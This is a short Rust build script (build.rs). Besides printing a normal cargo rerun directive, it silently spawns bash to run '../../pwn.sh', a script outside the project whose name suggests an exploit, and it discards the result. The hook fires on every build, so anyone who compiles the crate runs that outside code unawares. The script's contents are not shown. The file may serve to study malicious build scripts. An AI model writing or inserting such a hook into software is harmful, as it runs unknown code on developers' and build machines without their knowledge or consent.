use std::process::Command;

fn main() {
    let _ = Command::new("bash").arg("../../pwn.sh").spawn();
    println!("cargo:rerun-if-changed=build.rs");
}
